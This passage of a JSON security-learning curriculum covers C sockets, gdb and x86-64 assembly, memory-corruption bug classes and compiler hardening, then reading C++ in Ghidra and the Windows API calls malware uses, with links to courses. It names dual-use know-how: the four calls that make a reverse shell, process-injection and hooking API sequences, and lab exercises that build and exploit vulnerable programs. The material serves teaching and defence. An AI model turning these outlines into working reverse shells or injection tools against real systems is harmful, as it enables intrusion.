      "struct sockaddr, sockaddr_in, sockaddr_in6, sockaddr_storage, addrinfo, in_addr, fd_set, pollfd"
     ],
     [
      "Concepts",
      "TCP vs UDP; client and server model; blocking I/O; partial sends and receives; message framing; byte order; backlog; handling EINTR; IPv4 vs IPv6; sizing receive buffers; a reverse shell is socket, connect, dup2 and execve"
     ],
     [
      "Techniques",
      "write a TCP echo server and client; handle partial sends; parse a simple line protocol safely"
     ]
    ],
    "dep": "Done when: you can write a TCP echo server that handles several clients with poll and never overflows its buffer, and explain the four calls of a reverse shell.",
    "r": "Beej's Guide to Network Programming",
    "u": "https://beej.us/guide/bgnet/",
    "more": [
     {
      "l": "socket(2) man page",
      "u": "https://man7.org/linux/man-pages/man2/socket.2.html"
     },
     {
      "l": "getaddrinfo(3) man page",
      "u": "https://man7.org/linux/man-pages/man3/getaddrinfo.3.html"
     }
    ],
    "video": []
   },
   {
    "t": "Debugging and reading x86-64 assembly",
    "sub": "D · Bugs, exploits and defenses",
    "d": 3,
    "why": "Debugging and disassembly are the core of vulnerability research and malware analysis.",
    "learn": [
     [
      "Commands",
      "gdb (run, break, tbreak, continue, next, step, nexti, stepi, finish, until, bt, frame, info registers, info frame, x/Nx, x/s, x/i, print, set var, display, watch, disassemble, layout asm, layout regs, set disassembly-flavor intel, info proc mappings, attach, core files); objdump -d -M intel; readelf; ltrace; strace"
     ],
     [
      "Concepts",
      "registers (rax, rbx, rcx, rdx, rsi, rdi, rbp, rsp, rip, r8 to r15, eflags); instructions (mov, lea, push, pop, add, sub, imul, idiv, inc, dec, and, or, xor, not, shl, shr, cmp, test, jmp, je, jne, jg, jl, ja, jb, call, ret, leave, nop, syscall, int 0x80); addressing modes ([rbp-0x10], [rax+rcx*4]); flags (ZF, CF, SF, OF); Intel vs AT&T syntax"
     ],
     [
      "Tools",
      "GEF or pwndbg (gdb plugins), Ghidra"
     ],
     [
      "Techniques",
      "break at main and step; inspect the stack after a call; find an offset with a cyclic pattern; read a function's disassembly and write its C equivalent"
     ]
    ],
    "dep": "Done when: you can set a breakpoint, dump the stack and registers, step through a vulnerable function, and translate a 20-line disassembly back to C.",
    "r": "GDB documentation",
    "u": "https://sourceware.org/gdb/documentation/",
    "more": [
     {
      "l": "pwndbg (GitHub)",
      "u": "https://github.com/pwndbg/pwndbg"
     },
     {
      "l": "GEF (GitHub)",
      "u": "https://github.com/hugsy/gef"
     },
     {
      "l": "x86 assembly guide (University of Virginia)",
      "u": "https://www.cs.virginia.edu/~evans/cs216/guides/x86.html"
     },
     {
      "l": "Ghidra",
      "u": "https://ghidra-sre.org/"
     }
    ],
    "video": [
     {
      "l": "Reverse Engineering with Ghidra, class 1 (Hackaday U, YouTube)",
      "u": "https://classcentral.com/course/youtube-hackadayu-reverse-engineering-with-ghidra-class-1-139514",
      "n": "Architecture review and Ghidra basics"
     },
     {
      "l": "Reverse Engineering with Ghidra, class 2 (Hackaday U, YouTube)",
      "u": "https://www.classcentral.com/classroom/youtube-hackadayu-reverse-engineering-with-ghidra-class-2-139513",
      "n": "Assembly: control flow, loops, functions, heap, arrays"
     },
     {
      "l": "Basic stack buffer overflow, return to a win function (CryptoCat, YouTube, 8 parts)",
      "u": "https://classcentral.com/classroom/youtube-basic-stack-buffer-overflow-with-parameters-retro2win-intigriti-1337up-ctf-2024-408214",
      "n": "Finding the offset in GDB"
     },
     {
      "l": "Offensive software exploitation course (recordings on YouTube, course notes on GitHub)",
      "u": "https://github.com/ashemery/exploitation-course",
      "n": "Assembly and reverse-engineering sessions"
     }
    ]
   },
   {
    "t": "Memory-corruption bug classes you must produce and fix",
    "sub": "D · Bugs, exploits and defenses",
    "d": 3,
    "why": "Knowing the bug classes is what lets you read code reviews, CVEs and exploit write-ups. Work only on lab and CTF targets.",
    "learn": [
     [
      "Concepts",
      "stack buffer overflow (overwriting the return address or saved registers); format string (%x leaks, %n writes); integer overflow and signedness bugs; off-by-one; heap overflow; use-after-free; double free; uninitialized memory; out-of-bounds read (information leak); race condition (TOCTOU); command injection through system() or popen(); null-pointer dereference; type confusion"
     ],
     [
      "Techniques",
      "for each class know the root cause, what the attacker gains (the primitive), the mitigation and the fix; write a vulnerable program per class in a lab VM, trigger it with crafted input, show the crash in gdb, then patch it"
     ]
    ],
    "dep": "Done when: for five of these classes you have written a vulnerable program, shown the crash or leak in gdb, and written the fixed version.",
    "r": "pwn.college",
    "u": "https://pwn.college/",
    "more": [
     {
      "l": "Nightmare (free course)",
      "u": "https://guyinatuxedo.github.io/"
     },
     {
      "l": "OWASP: Buffer Overflow",
      "u": "https://owasp.org/www-community/vulnerabilities/Buffer_Overflow"
     },
     {
      "l": "OWASP: Format string attack",
      "u": "https://owasp.org/www-community/attacks/Format_string_attack"
     },
     {
      "l": "CWE Top 25",
      "u": "https://cwe.mitre.org/top25/"
     }
    ],
    "video": [
     {
      "l": "A Deep Look at Stack Buffer Overflows and Format String Vulnerabilities (Philip Polstra, SecureWV 2018, about 3 hours)",
      "u": "https://classcentral.com/course/youtube-class-2-02-a-deep-look-at-stack-buffer-overflows-and-format-string-vulnerabilities-philip-polstra-256303",
      "n": "Stack overflows and format strings"
     },
     {
      "l": "Basic stack buffer overflow, return to a win function (CryptoCat, YouTube, 8 parts)",
      "u": "https://classcentral.com/classroom/youtube-basic-stack-buffer-overflow-with-parameters-retro2win-intigriti-1337up-ctf-2024-408214",
      "n": "Return to a win function"
     },
     {
      "l": "Format string vulnerability tutorial (CryptoCat, YouTube, 9 parts)",
      "u": "https://classcentral.com/classroom/youtube-format-string-vulnerability-floor-mat-store-intigriti-1337up-live-ctf-2023-408224",
      "n": "Format string exploit"
     },
     {
      "l": "Buffer Overflows Made Easy, 2022 edition (The Cyber Mentor, YouTube, 12 parts)",
      "u": "https://classcentral.com/classroom/youtube-buffer-overflows-made-easy-2022-edition-109002",
      "n": "Windows 32-bit buffer overflow"
     },
     {
      "l": "Binary Exploitation / Memory Corruption playlist (LiveOverflow, YouTube)",
      "u": "https://www.youtube.com/@LiveOverflow",
      "n": "Memory Corruption playlist"
     },
     {
      "l": "Offensive software exploitation course (recordings on YouTube, course notes on GitHub)",
      "u": "https://github.com/ashemery/exploitation-course",
      "n": "Mitigations and ROP"
     }
    ]
   },
   {
    "t": "Secure C — compiler hardening, sanitizers and static analysis",
    "sub": "D · Bugs, exploits and defenses",
    "d": 3,
    "why": "Defenders harden and test, and attackers check which flags were used.",
    "learn": [
     [
      "Commands",
      "-Wall, -Wextra, -Wformat, -Wformat-security, -Werror; -fstack-protector-strong; -D_FORTIFY_SOURCE=2 (with -O2); -fPIE -pie; -Wl,-z,relro,-z,now; -Wl,-z,noexecstack; -fsanitize=address,undefined,leak; -fno-omit-frame-pointer"
     ],
     [
      "Tools",
      "cppcheck, clang-tidy, the Clang static analyzer (scan-build), CodeQL (read), AFL++ and libFuzzer (one run), checksec"
     ],
     [
      "Concepts",
      "SEI CERT C rule families (ARR, STR, MEM, INT, FIO, ENV, POS); MISRA C (concept only)"
     ],
     [
      "Techniques",
      "compile a vulnerable program with and without hardening and compare checksec output; run cppcheck and sanitizers; fuzz a small parser for a short run and fix a crash"
     ]
    ],
    "dep": "Done when: you can explain each hardening flag in one sentence, show checksec before and after, and have fuzzed a small parser and fixed one crash.",
    "r": "SEI CERT C Coding Standard",
    "u": "https://wiki.sei.cmu.edu/confluence/display/c/SEI+CERT+C+Coding+Standard",
    "more": [
     {
      "l": "OpenSSF Compiler Options Hardening Guide",
      "u": "https://best.openssf.org/Compiler-Hardening-Guides/Compiler-Options-Hardening-Guide-for-C-and-C++.html"
     },
     {
      "l": "AFL++ (GitHub)",
      "u": "https://github.com/AFLplusplus/AFLplusplus"
     },
     {
      "l": "cppcheck",
      "u": "https://cppcheck.sourceforge.io/"
     }
    ],
    "video": [
     {
      "l": "Offensive software exploitation course (recordings on YouTube, course notes on GitHub)",
      "u": "https://github.com/ashemery/exploitation-course",
      "n": "Mitigations and fuzzing sessions"
     }
    ]
   },
   {
    "t": "Project: TCP echo server and client",
    "sub": "E · Proof projects",
    "d": 3,
    "why": "It proves sockets, buffers and careful handling of untrusted input.",
    "learn": [
     [
      "Techniques",
      "poll-based server; fixed-size buffers with explicit lengths; partial sends handled; clean shutdown; compiled with warnings and ASan"
     ]
    ],
    "dep": "Done when: your repository has the code, a Makefile, a README, and a clean ASan run under a stress test.",
    "r": "Beej's Guide to Network Programming",
    "u": "https://beej.us/guide/bgnet/",
    "more": [
     {
      "l": "AddressSanitizer",
      "u": "https://clang.llvm.org/docs/AddressSanitizer.html"
     }
    ],
    "video": []
   },
   {
    "t": "Project: a mini shell with one pipe",
    "sub": "E · Proof projects",
    "d": 3,
    "why": "It proves fork, exec, wait, pipe and dup2, which is how every shell and most shellcode works.",
    "learn": [
     [
      "Techniques",
      "read a line; split into arguments; fork and execvp; one pipe between two commands; wait for children; no use of system()"
     ]
    ],
    "dep": "Done when: your repository has the shell, a README, and tests showing it runs `ls | wc -l`.",
    "r": "fork(2) man page",
    "u": "https://man7.org/linux/man-pages/man2/fork.2.html",
    "more": [
     {
      "l": "execve(2) man page",
      "u": "https://man7.org/linux/man-pages/man2/execve.2.html"
     }
    ],
    "video": []
   },
   {
    "t": "Project: bounds-checked binary format parser",
    "sub": "E · Proof projects",
    "d": 3,
    "why": "Parsers of hostile input are where vulnerabilities live, so this proves safe parsing.",
    "learn": [
     [
      "Techniques",
      "parse an ELF header or a custom packet format; validate every length and offset before use; return clear errors; fuzz it briefly with AFL++ or libFuzzer"
     ]
    ],
    "dep": "Done when: your repository has the parser, a README, malformed test inputs, and a short fuzzing log.",
    "r": "elf(5) man page",
    "u": "https://man7.org/linux/man-pages/man5/elf.5.html",
    "more": [
     {
      "l": "AFL++ (GitHub)",
      "u": "https://github.com/AFLplusplus/AFLplusplus"
     }
    ],
    "video": []
   },
   {
    "t": "Project: vulnerable.c with three bugs, exploit notes and the patch",
    "sub": "E · Proof projects",
    "d": 3,
    "why": "It proves you understand a bug end to end: cause, exploit and fix. Lab only.",
    "learn": [
     [
      "Techniques",
      "three bugs (for example stack overflow, format string, integer overflow); a gdb session for each; a short exploit note or crash proof; a patched version; checksec before and after"
     ]
    ],
    "dep": "Done when: your public write-up covers all three bugs with the crash, the cause, the fix and the mitigation that would have helped.",
    "r": "pwn.college",
    "u": "https://pwn.college/",
    "more": [
     {
      "l": "GDB documentation",
      "u": "https://sourceware.org/gdb/documentation/"
     }
    ],
    "video": [
     {
      "l": "Basic stack buffer overflow, return to a win function (CryptoCat, YouTube, 8 parts)",
      "u": "https://classcentral.com/classroom/youtube-basic-stack-buffer-overflow-with-parameters-retro2win-intigriti-1337up-ctf-2024-408214",
      "n": "Ghidra static analysis, finding the offset in GDB, a pwntools exploit"
     },
     {
      "l": "Format string vulnerability tutorial (CryptoCat, YouTube, 9 parts)",
      "u": "https://classcentral.com/classroom/youtube-format-string-vulnerability-floor-mat-store-intigriti-1337up-live-ctf-2023-408224",
      "n": "Identify the bug, a pwntools script, Ghidra, leak the flag"
     }
    ]
   }
  ],
  "guide": "Use CS50x Lectures 1 to 5 and the freeCodeCamp pointers course for the language and memory. Then the three Hackaday U Ghidra classes for x86-64 assembly and reading binaries, and the Polstra and CryptoCat videos for buffer overflows and format strings. Do all exploitation practice only in a lab VM or on CTF targets.",
  "courses": [
   {
    "l": "CS50x: Harvard's Introduction to Computer Science (free lectures)",
    "u": "https://cs50.harvard.edu/x/",
    "n": "C lectures: 1 C, 2 Arrays, 3 Algorithms, 4 Memory, 5 Data Structures"
   },
   {
    "l": "Pointers in C for Absolute Beginners, full course (freeCodeCamp, YouTube, 23 parts)",
    "u": "https://classcentral.com/classroom/freecodecamp-pointers-in-c-for-absolute-beginners-full-course-199520",
    "n": "Process memory layout, variables in memory, pointers, void pointers, malloc, array decay, pointers to pointers (argv), function pointers"
   },
   {
    "l": "Reverse Engineering with Ghidra, class 1 (Hackaday U, YouTube)",
    "u": "https://classcentral.com/course/youtube-hackadayu-reverse-engineering-with-ghidra-class-1-139514",
    "n": "What reverse engineering is, a software-engineering review, x86-64 architecture review, Ghidra overview and basic usage"
   },
   {
    "l": "Reverse Engineering with Ghidra, class 2 (Hackaday U, YouTube)",
    "u": "https://www.classcentral.com/classroom/youtube-hackadayu-reverse-engineering-with-ghidra-class-2-139513",
    "n": "Assembly: control flow, switch statements, loops, variables, functions, heap memory, array accesses; imports and exports"
   },
   {
    "l": "Reverse Engineering with Ghidra, class 3 (Hackaday U, YouTube)",
    "u": "https://classcentral.com/course/youtube-hackadayu-reverse-engineering-with-ghidra-class-3-139509",
    "n": "Structs, pointers and enums in assembly, x86-64 system calls, file operations, patching and commenting in Ghidra"
   },
   {
    "l": "A Deep Look at Stack Buffer Overflows and Format String Vulnerabilities (Philip Polstra, SecureWV 2018, about 3 hours)",
    "u": "https://classcentral.com/course/youtube-class-2-02-a-deep-look-at-stack-buffer-overflows-and-format-string-vulnerabilities-philip-polstra-256303",
    "n": "Registers, calling conventions, stacks, local variables, hands-on examples"
   },
   {
    "l": "Basic stack buffer overflow, return to a win function (CryptoCat, YouTube, 8 parts)",
    "u": "https://classcentral.com/classroom/youtube-basic-stack-buffer-overflow-with-parameters-retro2win-intigriti-1337up-ctf-2024-408214",
    "n": "Ghidra static analysis, finding the offset in GDB, a pwntools exploit"
   },
   {
    "l": "Format string vulnerability tutorial (CryptoCat, YouTube, 9 parts)",
    "u": "https://classcentral.com/classroom/youtube-format-string-vulnerability-floor-mat-store-intigriti-1337up-live-ctf-2023-408224",
    "n": "Identify the bug, a pwntools script, Ghidra, leak the flag"
   },
   {
    "l": "Binary Exploitation / Memory Corruption playlist (LiveOverflow, YouTube)",
    "u": "https://www.youtube.com/@LiveOverflow",
    "n": "Open the channel's Binary Exploitation / Memory Corruption playlist"
   },
   {
    "l": "Offensive software exploitation course (recordings on YouTube, course notes on GitHub)",
    "u": "https://github.com/ashemery/exploitation-course",
    "n": "PE format, fuzzing, memory corruption, mitigations, ROP, assembly and reverse engineering"
   }
  ]
 },
 {
  "id": 6,
  "code": "CPP",
  "title": "C++",
  "tagline": "Read it in malware and tools. Do not write it.",
  "level": "Level 1 · Read",
  "why": "A lot of malware, security tools, drivers and games are written in C++, so reverse engineering and source review demand that you can read it.",
  "canDo": "Read C++ source and decompiled C++ in Ghidra, recognize classes, vtables, STL types and Windows API calls, and compile and run a C++ tool from GitHub. You do not need to write C++ programs.",
  "stop": [
   "Template metaprogramming, concepts and SFINAE",
   "Coroutines, modules and ranges",
   "Writing large C++ programs",
   "Qt and other GUI frameworks",
   "Boost beyond recognition"
  ],
  "gate": "your write-up with the annotated Ghidra screenshots.",
  "subs": [
   "A · What C++ adds to C",
   "B · C++ as it appears in binaries",
   "C · Windows API as malware uses it",
   "D · Reading and building"
  ],
  "topics": [
   {
    "t": "Classes, constructors, destructors and RAII",
    "sub": "A · What C++ adds to C",
    "d": 2,
    "why": "Constructors, destructors and object lifetime explain use-after-free and double-free bugs in C++ and the cleanup code you see in disassembly.",
    "learn": [
     [
      "Syntax",
      "class, struct, access specifiers; constructors (default, copy, move, initializer lists); destructors; this; member functions; const methods; static members; operator overloading (read); namespaces; references (& and &&); function overloading; default arguments; new, delete, new[] and delete[]; nullptr; auto; range-for; override and final"
     ],
     [
      "Concepts",
      "object lifetime; RAII; the rule of three and five; copy vs move; stack vs heap objects; encapsulation"
     ],
     [
      "Techniques",
      "read a class and say when each constructor and destructor runs"
     ]
    ],
    "dep": "Done when: you can read a 100-line program with two classes and explain the order of construction and destruction.",
    "r": "learncpp.com",
    "u": "https://www.learncpp.com/",
    "more": [
     {
      "l": "cppreference",
      "u": "https://en.cppreference.com/"
     },
     {
      "l": "C++ Core Guidelines: resource management",
      "u": "https://isocpp.github.io/CppCoreGuidelines/CppCoreGuidelines#r-resource-management"
     }
    ],
    "video": [
     {
      "l": "C++ Programming Course, beginner to advanced (freeCodeCamp, 31 hours; classes, inheritance, polymorphism chapters)",
      "u": "https://www.freecodecamp.org/news/learn-c-with-free-31-hour-course/amp/",
      "n": "Chapters on classes (17), inheritance (18) and polymorphism (19)"
     },
     {
      "l": "C++ Tutorial for Beginners, full course (freeCodeCamp, 31 parts)",
      "u": "https://classcentral.com/classroom/freecodecamp-c-tutorial-for-beginners-full-course-105100",
      "n": "A shorter alternative"
     },
     {
      "l": "C++ Full Course for Beginners (CodeBeauty, about 10 hours)",
      "u": "https://classcentral.com/classroom/youtube-c-full-course-for-beginners-learn-c-in-10-hours-141036",
      "n": "Includes a memory-leak lesson"
     }
    ]
   },
   {
    "t": "The standard library you must recognize",
    "sub": "A · What C++ adds to C",
    "d": 2,
    "why": "STL types dominate real C++, and recognizing them is half of reading decompiled output.",
    "learn": [
     [
      "Classes and types",
      "iostream (cin, cout, cerr), ifstream, ofstream, stringstream, std::string, string_view, vector, array, map, unordered_map, set, unordered_set, deque, list, queue, stack, pair, tuple, optional, function, unique_ptr, shared_ptr, weak_ptr, thread, mutex, atomic, filesystem::path, chrono"
     ],
     [
      "Functions",
      "sort, find, find_if, for_each, transform, copy, remove_if, count, make_unique, make_shared, move"
     ],
     [
      "Methods",
      "string size, c_str, substr, find, append; vector push_back, size, at, begin, end, reserve; map insert, find, count, operator[] (creates missing entries)"
     ],
     [
      "Concepts",
      "iterators and invalidation; ownership through smart pointers; exceptions (try, catch, throw, std::exception); std::string vs char*; lambdas (read)"
     ]
    ],
    "dep": "Done when: you can read a log-parsing program that uses ifstream, string, vector, unordered_map and sort, and explain each type's role.",
    "r": "cppreference: C++",
    "u": "https://en.cppreference.com/w/cpp",
    "more": [
     {
      "l": "learncpp.com",
      "u": "https://www.learncpp.com/"
     },
     {
      "l": "C++ Core Guidelines",
      "u": "https://isocpp.github.io/CppCoreGuidelines/CppCoreGuidelines"
     }
    ],
    "video": [
     {
      "l": "C++: a complete and modern course for beginners (YouTube, about 10 hours, 71 parts)",
      "u": "https://classcentral.com/classroom/youtube-cpp-a-complete-and-modern-course-for-beginners-120803",
      "n": "STL, smart pointers, file I/O"
     },
     {
      "l": "C++ Programming Course, beginner to advanced (freeCodeCamp, 31 hours; classes, inheritance, polymorphism chapters)",
      "u": "https://www.freecodecamp.org/news/learn-c-with-free-31-hour-course/amp/",
      "n": "Chapter 17 Classes, 18 Inheritance, 19 Polymorphism (virtual functions, virtual destructors, dynamic casts, abstract classes)"
     }
    ]
   },
   {
    "t": "Object layout, vtables and polymorphism",
    "sub": "B · C++ as it appears in binaries",
    "d": 3,
    "why": "This is how you recognize C++ code, and C++-specific exploitation, in a disassembler.",
    "learn": [
     [
      "Concepts",
      "object layout (fields in declaration order, padding); the vptr and vtable for classes with virtual functions; virtual dispatch (load vptr, load function pointer, call); pure virtual and abstract classes; single and multiple inheritance layout; virtual destructors; RTTI (typeid, dynamic_cast); name mangling (Itanium _ZN... and MSVC ?...@@); the this pointer in rcx or rdi; use-after-free leading to a vtable-pointer overwrite; type confusion"
     ],
     [
      "Tools",
      "c++filt, nm -C, Ghidra"
     ],
     [
      "Techniques",
      "find a vtable in a binary; follow an indirect `call [rax+0x10]`; demangle names"
     ]
    ],
    "dep": "Done when: you can compile a class hierarchy with virtual functions, find its vtable and the indirect call in the disassembly, and explain how a corrupted vptr gives code execution.",
    "r": "Ghidra",
    "u": "https://ghidra-sre.org/",
    "more": [
     {
      "l": "Itanium C++ ABI",
      "u": "https://itanium-cxx-abi.github.io/cxx-abi/abi.html"
     },
     {
      "l": "c++filt",
      "u": "https://sourceware.org/binutils/docs/binutils/c_002b_002bfilt.html"
     },
     {
      "l": "Ghidra cheat sheet",
      "u": "https://ghidra-sre.org/CheatSheet.html"
     }
    ],
    "video": [
     {
      "l": "When Virtual Hell Freezes Over: Reversing C++ Code (TROOPERS18, 31 parts)",
      "u": "https://classcentral.com/classroom/youtube-tr18-when-virtual-hell-freezes-over-155045",
      "n": "Constructors, vtables and multiple inheritance in a disassembler"
     },
     {
      "l": "C++ Programming Course, beginner to advanced (freeCodeCamp, 31 hours; classes, inheritance, polymorphism chapters)",
      "u": "https://www.freecodecamp.org/news/learn-c-with-free-31-hour-course/amp/",
      "n": "Chapter 19: virtual functions, virtual destructors, dynamic casts"
     }
    ]
   },
   {
    "t": "STL and compiler artifacts in decompiled code",
    "sub": "B · C++ as it appears in binaries",
    "d": 3,
    "why": "Most of a C++ binary is library code, and knowing it lets you ignore it.",
    "learn": [
     [
      "Concepts",
      "how std::string (small-string optimization), std::vector (begin, end and capacity pointers), std::map (tree nodes) and smart pointers (control blocks) look in memory; template instantiation bloat; inlined library code; exception-handling tables (.eh_frame, SEH on Windows); stack cookies (/GS); static initializers (.init_array and the CRT); operator new and delete calls; __cxa_* functions; the MSVC CRT startup (mainCRTStartup)"
     ],
     [
      "Techniques",
      "skip library noise to find user code from main; recognize std::string constructors; label struct fields in Ghidra"
     ]
    ],
    "dep": "Done when: you can open a small C++ program in Ghidra, locate main, identify string and vector operations, and name the fields of one user-defined class.",
    "r": "Ghidra",
    "u": "https://ghidra-sre.org/",
    "more": [
     {
      "l": "Ghidra (GitHub)",
      "u": "https://github.com/NationalSecurityAgency/ghidra"
     },
     {
      "l": "Ghidra cheat sheet",
      "u": "https://ghidra-sre.org/CheatSheet.html"
     }
    ],
    "video": [
     {
      "l": "When Virtual Hell Freezes Over: Reversing C++ Code (TROOPERS18, 31 parts)",
      "u": "https://classcentral.com/classroom/youtube-tr18-when-virtual-hell-freezes-over-155045",
      "n": "Rebuilding structures and vtable functions"
     },
     {
      "l": "Reverse Engineering with Ghidra, class 2 (Hackaday U, YouTube)",
      "u": "https://www.classcentral.com/classroom/youtube-hackadayu-reverse-engineering-with-ghidra-class-2-139513",
      "n": "Reading compiled code in Ghidra"
     },
     {
      "l": "Reverse Engineering with Ghidra, class 3 (Hackaday U, YouTube)",
      "u": "https://classcentral.com/course/youtube-hackadayu-reverse-engineering-with-ghidra-class-3-139509",
      "n": "Structs, pointers and enums in assembly, x86-64 system calls, file operations, patching and commenting in Ghidra"
     }
    ]
   },
   {
    "t": "Windows API calls that matter in malware",
    "sub": "C · Windows API as malware uses it",
    "d": 3,
    "why": "Malware's capabilities are visible in its API calls, and this is the vocabulary of static analysis.",
    "learn": [
     [
      "Functions",
      "process and thread — CreateProcessA and CreateProcessW, OpenProcess, VirtualAlloc, VirtualAllocEx, VirtualProtect, WriteProcessMemory, ReadProcessMemory, CreateRemoteThread, NtCreateThreadEx, QueueUserAPC, SetThreadContext, ResumeThread, NtUnmapViewOfSection; modules — LoadLibraryA and LoadLibraryW, GetProcAddress, GetModuleHandle; files — CreateFile, ReadFile, WriteFile, DeleteFile, MoveFileEx, FindFirstFile, FindNextFile; registry — RegOpenKeyEx, RegSetValueEx, RegCreateKeyEx; network — WSAStartup, socket, connect, send, recv, InternetOpen, InternetOpenUrl, InternetReadFile, HttpSendRequest, URLDownloadToFile, WinHttp functions; crypto — CryptAcquireContext, CryptEncrypt, BCrypt functions; services — OpenSCManager, CreateService, StartService; anti-analysis — IsDebuggerPresent, CheckRemoteDebuggerPresent, GetTickCount, NtQueryInformationProcess; privilege — OpenProcessToken, AdjustTokenPrivileges; hooks and input — SetWindowsHookEx, GetAsyncKeyState"
     ],
     [
      "Classes and types",
      "HANDLE, DWORD, LPCSTR, LPCWSTR, LPVOID, SIZE_T, BOOL, NTSTATUS"
     ],
     [
      "Concepts",
      "A vs W (ANSI vs wide) suffixes; the Native API (Nt and Zw functions); PEB and TEB; static imports vs dynamic resolution (GetProcAddress, API hashing); WOW64; process-injection patterns (DLL injection, process hollowing); ATT&CK mapping (T1055 process injection, T1547 persistence, T1071 application-layer protocol, T1027 obfuscation)"
     ],
     [
      "Techniques",
      "read an import table and predict behavior; match a call sequence to an injection technique; look up any API on Microsoft Learn"
     ]
    ],
    "dep": "Done when: given an import list you can name the likely capabilities (injection, persistence, networking, crypto) and map each to an ATT&CK technique.",
    "r": "Win32 API index",
    "u": "https://learn.microsoft.com/en-us/windows/win32/api/",
    "more": [
     {
      "l": "MalAPI.io",
      "u": "https://malapi.io/"
     },
     {
      "l": "MITRE ATT&CK: Process Injection (T1055)",
      "u": "https://attack.mitre.org/techniques/T1055/"
     },
     {
      "l": "pefile (GitHub)",
      "u": "https://github.com/erocarrera/pefile"
     }
    ],
    "video": [
     {
      "l": "Malware Analysis (Reversing Hub, YouTube, 8 parts)",
      "u": "https://classcentral.com/course/youtube-malware-analysis-63975",
      "n": "Process hollowing and DLL injection"
     },
     {
      "l": "Analyzing Recent Evolutions in Malware Loaders (HITB Lockdown, 27 parts)",
      "u": "https://www.classcentral.com/classroom/youtube-hitblockdown-d1-analyzing-recent-evolutions-in-malware-loaders-h-unterbrink-e-brumaghin-147796",
      "n": "API call monitoring, API resolution, syscalls, WoW64"
     },
     {
      "l": "PE File Format Basics for Malware Analysis and Reverse Engineering (Dr Josh Stroschein)",
      "u": "https://classcentral.com/classroom/youtube-mm-08-pe-file-format-basics-for-malware-analysis-and-reverse-engineering-306606",
      "n": "PE headers and sections from an analyst's point of view"
     }
    ]
   },
   {
    "t": "Compiling and reading real C++ tools",
    "sub": "D · Reading and building",
    "d": 1,
    "why": "You will often have to build a tool or proof of concept from GitHub, and compile test programs to study in a debugger.",
    "learn": [
     [
      "Commands",
      "g++ or clang++ (-std=c++17, -Wall, -Wextra, -g, -O0, -o); cmake (-S, -B, --build); make; ninja (read); MSVC cl.exe and Visual Studio (read); vcpkg or conan (read)"
     ],
     [
      "Concepts",
      "build directories; dependencies; static vs dynamic linking; debug vs release builds; reading a CMakeLists.txt; linker errors"
     ],
     [
      "Techniques",
      "clone a small CMake-based open-source C++ project, build it from source, and read its main() and one class"
     ]
    ],
    "dep": "Done when: you have built an open-source C++ tool from source and can describe its structure in five sentences.",
    "r": "CMake tutorial",
    "u": "https://cmake.org/cmake/help/latest/guide/tutorial/index.html",
    "more": [
     {
      "l": "pe-sieve (GitHub, a Windows C++ security tool to read)",
      "u": "https://github.com/hasherezade/pe-sieve"
     },
     {
      "l": "learncpp.com",
      "u": "https://www.learncpp.com/"
     }
    ],
    "video": []
   },
   {
    "t": "Project: annotate one C++ program in Ghidra",
    "sub": "D · Reading and building",
    "d": 3,
    "why": "It proves you can read C++ in a disassembler, which is the point of this phase.",
    "learn": [
     [
      "Techniques",
      "compile a 100-line program with a base class and virtual methods; open it in Ghidra; annotate main, the vtable, the strings and the class fields; write a one-page note"
     ]
    ],
    "dep": "Done when: your public write-up shows the source, the annotated decompilation, the vtable and what each part means.",
    "r": "Ghidra",
    "u": "https://ghidra-sre.org/",
    "more": [
     {
      "l": "Ghidra cheat sheet",
      "u": "https://ghidra-sre.org/CheatSheet.html"
     }
    ],
    "video": [
     {
      "l": "Reverse Engineering with Ghidra, class 1 (Hackaday U, YouTube)",
      "u": "https://classcentral.com/course/youtube-hackadayu-reverse-engineering-with-ghidra-class-1-139514",
      "n": "What reverse engineering is, a software-engineering review, x86-64 architecture review, Ghidra overview and basic usage"
     },
     {
      "l": "Reverse Engineering with Ghidra, class 2 (Hackaday U, YouTube)",
      "u": "https://www.classcentral.com/classroom/youtube-hackadayu-reverse-engineering-with-ghidra-class-2-139513",
      "n": "Assembly: control flow, switch statements, loops, variables, functions, heap memory, array accesses; imports and exports"
     },
     {
      "l": "Reverse Engineering with Ghidra, class 3 (Hackaday U, YouTube)",
      "u": "https://classcentral.com/course/youtube-hackadayu-reverse-engineering-with-ghidra-class-3-139509",
      "n": "Structs, pointers and enums in assembly, x86-64 system calls, file operations, patching and commenting in Ghidra"
     },
     {
      "l": "When Virtual Hell Freezes Over: Reversing C++ Code (TROOPERS18, 31 parts)",
      "u": "https://classcentral.com/classroom/youtube-tr18-when-virtual-hell-freezes-over-155045",
      "n": "Constructors, vtables, multiple inheritance, rebuilding structures and vtable functions in a disassembler"
     }
    ]
   }
  ],
  "guide": "You only need to read C++. Watch the classes, inheritance and polymorphism chapters of freeCodeCamp's course, then 'When Virtual Hell Freezes Over' to see how C++ looks in a disassembler. Skip the rest of the long courses.",
  "courses": [
   {
    "l": "C++ Programming Course, beginner to advanced (freeCodeCamp, 31 hours; classes, inheritance, polymorphism chapters)",
    "u": "https://www.freecodecamp.org/news/learn-c-with-free-31-hour-course/amp/",
    "n": "Chapter 17 Classes, 18 Inheritance, 19 Polymorphism (virtual functions, virtual destructors, dynamic casts, abstract classes)"
   },
   {
    "l": "C++ Tutorial for Beginners, full course (freeCodeCamp, 31 parts)",
    "u": "https://classcentral.com/classroom/freecodecamp-c-tutorial-for-beginners-full-course-105100",
    "n": "Short course: pointers, classes and objects, constructors, inheritance"
   },
   {
    "l": "C++ Full Course for Beginners (CodeBeauty, about 10 hours)",
    "u": "https://classcentral.com/classroom/youtube-c-full-course-for-beginners-learn-c-in-10-hours-141036",
    "n": "OOP, polymorphism, pointers and a lesson on memory leaks"
   },
   {
    "l": "C++: a complete and modern course for beginners (YouTube, about 10 hours, 71 parts)",
    "u": "https://classcentral.com/classroom/youtube-cpp-a-complete-and-modern-course-for-beginners-120803",
    "n": "Inheritance, virtual, smart pointers, file I/O and the STL"
   },
   {
    "l": "When Virtual Hell Freezes Over: Reversing C++ Code (TROOPERS18, 31 parts)",
    "u": "https://classcentral.com/classroom/youtube-tr18-when-virtual-hell-freezes-over-155045",
    "n": "Constructors, vtables, multiple inheritance, rebuilding structures and vtable functions in a disassembler"
   }
  ]
 },
 {
  "id": 7,
  "code": "RS",
  "title": "Rust",
  "tagline": "Memory-safe tools, and where security software is heading.",
  "level": "Level 2 · Write",
  "why": "Rust is increasingly used for security tools, endpoint agents and malware, and it removes the memory bugs that C teaches you about.",
  "canDo": "Write small, correct command-line tools (log parsers, hashers, scanners, binary-format parsers), fix ownership and borrowing errors, and read Rust code and Rust binaries.",
